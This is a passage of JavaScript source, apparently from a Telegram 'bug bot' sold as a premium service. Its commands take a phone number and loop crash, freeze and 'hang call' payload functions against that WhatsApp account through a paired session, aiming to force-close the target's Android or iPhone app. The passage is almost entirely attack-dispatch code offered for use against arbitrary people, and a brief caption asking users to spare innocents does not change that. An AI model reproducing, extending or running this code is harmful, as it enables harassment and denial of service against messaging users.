            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      });
    } catch (fallbackError) {
      await ctx.telegram.editMessageText(
        chatId,
        waitMsg.message_id,
        undefined,
        `<blockquote>❌ ᴛᴀsᴡᴇᴇʀ ᴘʀᴏᴄᴇss ɴᴀʜɪ ʜᴏ sᴀᴋɪ / ᴀᴘɪ sᴇʀᴠᴇʀ ᴍᴇɪɴ ᴇʀʀᴏʀ ʜᴀɪ.</blockquote>`,
        {
          parse_mode: "HTML"
        }
      ).catch(() => {});
    }
  }
});

// ====================== BUG COMMANDS ======================
const getActiveSafeSock = (preferSock) => {
  const s = preferSock || (typeof sock !== "undefined" ? sock : null) || (typeof global !== "undefined" && global.sharedSock) || null;
  if (!s) {
    console.log(chalk.red("[getActiveSafeSock] koi sock nahi mila"));
    return null;
  }
  return createSafeSock(s) || s;
};

// Always resolve attack sock from ctx
const resolveAttackSock = (ctx) => {
  const s = (ctx && ctx.userSock) || (ctx && getSockForUser(ctx.from.id)) || sock || (typeof global !== "undefined" && global.sharedSock) || null;
  if (!s) return null;
  return (typeof createSafeSock === "function" ? createSafeSock(s) : s) || s;
};


bot.command(/fcmsg/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /fcmsg 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(sock);

  await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Forceclose one msg
┊々 Status: Kamyab
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}` }
      ]]
    }
  });

  (async () => {
    const fn = typeof efcehbkp === "function"
      ? efcehbkp
      : (s, t) => VexoAllInOneEvoran(s, t, { mode: "evoran", loops: 2, gapMs: 800, finalBlowLoops: 1 });
    for (let i = 0; i < 5; i++) {
      if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
      await fn(safeSock, target).catch((e) => console.error("fcmsg err:", e.message));
      await sleep(600);
    }
  })();
});

bot.command(/forcenity/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /forcenity 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(sock);

  await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: forceclose infinity
┊々 Status: Kamyab
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}` }
      ]]
    }
  });

  (async () => {
    const fn = typeof FCByRan === "function"
      ? FCByRan
      : (s, t) => VexoAllInOneEvoran(s, t, { mode: "evoran", loops: 3, gapMs: 800, finalBlowLoops: 2 });
    for (let i = 0; i < 5; i++) {
      if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
      await fn(safeSock, target).catch((e) => console.error("forcenity err:", e.message));
      await sleep(600);
    }
  })();
});

bot.command(/fcduration/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /fcduration 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(sock);

  await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Forclose X delay
┊々 Status: Kamyab
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}` }
      ]]
    }
  });

  (async () => {
    const fn = typeof DelayXforce === "function"
      ? DelayXforce
      : (s, t) => VexoAllInOneEvoran(s, t, { mode: "delayx", loops: 3, gapMs: 700, finalBlowLoops: 1 });
    for (let i = 0; i < 5; i++) {
      if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
      await fn(safeSock, target).catch((e) => console.error("fcduration err:", e.message));
      await sleep(600);
    }
  })();
});

bot.command(/forcexy/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /forcexy 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(sock);

  await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Forclose No click
┊々 Status: Kamyab
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}` }
      ]]
    }
  });

  (async () => {
    const fn = typeof ForcloseNew === "function"
      ? ForcloseNew
      : (s, t) => VexoAllInOneEvoran(s, t, { mode: "triple", loops: 3, gapMs: 700, finalBlowLoops: 1 });
    for (let i = 0; i < 5; i++) {
      if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
      await fn(safeSock, target).catch((e) => console.error("forcexy err:", e.message));
      await sleep(600);
    }
  })();
});

bot.command(/delayspam/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /delayspam 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(sock);

  await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay spam allowed
┊々 Status: Kamyab
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}` }
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 35; i++) {
      if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
      if (typeof nonu0 === "function") {
        await nonu0(target).catch((e) => console.error("delayspam err:", e.message));
      } else {
        await invis(safeSock || sock, target).catch((e) => console.error("delayspam err:", e.message));
      }
      await sleep(650);
    }
  })();
});

bot.command(["rizoxforce", "Losfc", "rizoforce"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /rizoxforce 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  const target = phone + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(sock);

  const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: RIZO XFORCE — android force close
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;

  try {
    await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: fullCaption,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [[
                  { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
        ]]
      }
    });

    (async () => {
      const attackSock = safeSock || sock;
      if (!attackSock) {
        console.log("[Losfc] attackSock null - abort");
        return;
      }
      console.log("[Losfc] attack start →", target);
      for (let i = 0; i < 25; i++) {
        try {
          await CallOldXT(attackSock, target);
        } catch (e) {
          console.log("[Losfc] round err", e.message);
        }
        await sleep(350);
      }
      console.log("[Losfc] attack done →", target);
    })();
  } catch (err) {
    console.error("Error in /Losfc:", err);
    await ctx.reply("❌ ☇ Command chalate waqt error aaya.");
  }
});


bot.command(["rizodelay", "sperma", "rizod1"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /rizodelay 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  let target = phone + "@s.whatsapp.net";
  let mention = false;
  const safeSock = getActiveSafeSock(sock);

  const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay can spam
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;

  try {
    const sentMsg = await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: fullCaption,
      parse_mode: "HTML",
      reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

    const processMessageId = sentMsg.message_id;

    (async () => {
      for (let i = 0; i < 40; i++) {
        if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
        await invis(safeSock || sock, target).catch((e) => console.error("sperma err:", e.message));
        await sleep(650);
      }
    })();
  } catch (err) {
    console.error("sperma command mein error:", err);
  }
});

bot.command(["rizoxflow", "Xflow", "rizod2"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /rizoxflow 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  let target = phone + "@s.whatsapp.net";
  let mention = false;
  const safeSock = getActiveSafeSock(sock);

  const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay can spam
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;

  try {
    const sentMsg = await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: fullCaption,
      parse_mode: "HTML",
      reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

    const processMessageId = sentMsg.message_id;

    (async () => {
      for (let i = 0; i < 12; i++) {
        if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
        await DelayTagSw(safeSock || sock, target).catch((e) => console.error("Xflow err:", e.message));
        await sleep(1000);
      }
    })();
  } catch (err) {
    console.error("Xflow command mein error:", err);
  }
});

bot.command(["rizoxhard", "hardelay", "rizohard"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /rizoxhard 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  let target = phone + "@s.whatsapp.net";
  let mention = false;
  const safeSock = getActiveSafeSock(sock);

  const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: RIZO XHARD — hard delay
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;

  try {
    const sentMsg = await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: fullCaption,
      parse_mode: "HTML",
      reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

    const processMessageId = sentMsg.message_id;

    (async () => {
      for (let i = 0; i < 70; i++) {
        if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
        await KebabDay(safeSock || sock, target).catch((e) => console.error("hardelay err:", e.message));
        await sleep(1300);
      }
    })();
  } catch (err) {
    console.error("hardelay command mein error:", err);
  }
});

bot.command(["rizofreeze", "Losday", "rizojam"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /rizofreeze 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  let target = phone + "@s.whatsapp.net";
  let mention = false;
  const safeSock = getActiveSafeSock(sock);

  const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay x freeze hard 
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;

  try {
    const sentMsg = await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: fullCaption,
      parse_mode: "HTML",
      reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

    const processMessageId = sentMsg.message_id;

    (async () => {
      for (let i = 0; i < 70; i++) {
        if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
        await DelayXfreezeNewV1(safeSock, target).catch((e) => console.error("Losday err:", e.message));
        await sleep(1000);
      }
    })();
  } catch (err) {
    console.error("Losday command mein error:", err);
  }
});

bot.command(["rizoios", "iosxspam", "rizofcios"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /rizoios 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  let target = phone + "@s.whatsapp.net";
  let mention = false;
  const safeSock = getActiveSafeSock(sock);

  const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Forceclose ios invisble
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;

  try {
    const sentMsg = await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: fullCaption,
      parse_mode: "HTML",
      reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

    const processMessageId = sentMsg.message_id;

    (async () => {
      for (let i = 0; i < 30; i++) {
        if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
        await ioscrash(safeSock || sock, target).catch((e) => console.error("iosxspam err:", e.message));
      }
    })();
  } catch (err) {
    console.error("iosxspam command mein error:", err);
  }
});

bot.command(["rizocrash", "xipon", "rizoiphone"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /rizocrash 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  let target = phone + "@s.whatsapp.net";
  let mention = false;
  const safeSock = getActiveSafeSock(sock);

  const fullCaption = `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 x 𝙽𝙾𝙱𝙸𝚃𝙰 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: RIZO CRASH — iPhone
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;

  try {
    const sentMsg = await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: fullCaption,
      parse_mode: "HTML",
      reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

    const processMessageId = sentMsg.message_id;

    (async () => {
      for (let i = 0; i < 50; i++) {
        if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
        await IosCrashParsing(safeSock || sock, target).catch((e) => console.error("xipon err:", e.message));
        await sleep(650);
      }
    })();
  } catch (err) {
    console.error("xipon command mein error:", err);
  }
});

// ====================== NEW HANG COMMANDS ======================
function makeBugCaption(target, typeName) {
  return `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${target}
┊々 Type: ${typeName}
┊々 Status: Kamyab</code></pre>

<b>NOTE: BEQASOOR LOGON PAR BUG NA CHALAYEIN</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Matlab: Allah tumhare liye aasani chahta hai aur mushkil nahi chahta.</blockquote>`;
}

async function runHangCommand(ctx, cmdName, typeName, payloadFn, loops, delayMs) {
  const active = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!active) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");

  const q = (ctx.message.text || "").split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /${cmdName} 62×××`);

  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;

  const target = phone + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(active);

  try {
    await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
      caption: makeBugCaption(q, typeName),
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [[{ text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary" }]]
      }
    });

    (async () => {
      for (let i = 0; i < loops; i++) {
        if (!(ctx.userSock || getSockForUser(ctx.from.id) || (isWhatsAppConnected && sock))) break;
        try {
          await payloadFn(safeSock || active, target);
        } catch (e) {
          console.error(`${cmdName} err:`, e.message);
        }
        await sleep(delayMs);
      }
    })();
  } catch (err) {
    console.error(`Error in /${cmdName}:`, err);
    await ctx.reply("❌ ☇ Command chalate waqt error aaya.");
  }
}

bot.command(["rizohang", "hangcall", "rizocall"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  await runHangCommand(ctx, "hangcall", "Hang Call V1 (call permission flood)", HangCallV1, 8, 500);
});

bot.command(["rizohang2", "hangv2"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  await runHangCommand(ctx, "hangv2", "Hang Call V2 (offer + mentions)", HangCallV2, 6, 700);
});

bot.command(["rizohangf", "hangfreeze"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  await runHangCommand(ctx, "hangfreeze", "Hang Freeze (status + call hybrid)", HangFreeze, 6, 800);
});

bot.command(["rizohangl", "hangloop"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  await runHangCommand(ctx, "hangloop", "Hang Loop (contacts + call)", HangLoop, 5, 900);
});

bot.command(["rizohangx", "hangx"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  await runHangCommand(ctx, "hangx", "Hang X (viewOnce call bomb)", HangX, 7, 600);
});

bot.command(["rizohangmax", "hangmax"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  // stacked hang - all payloads
  const active = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!active) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const q = (ctx.message.text || "").split(" ")[1];
  if (!q) return ctx.reply("🪧 ☇ Format: /rizohangmax 62×××");
  const phone = q.replace(/[^0-9]/g, "");
  if (!phone) return ctx.reply("❌ ☇ Number valid nahi hai");
  if (guardSelfTarget(ctx, phone)) return;
  const target = phone + "@s.whatsapp.net";
  const safeSock = getActiveSafeSock(active);
  try {
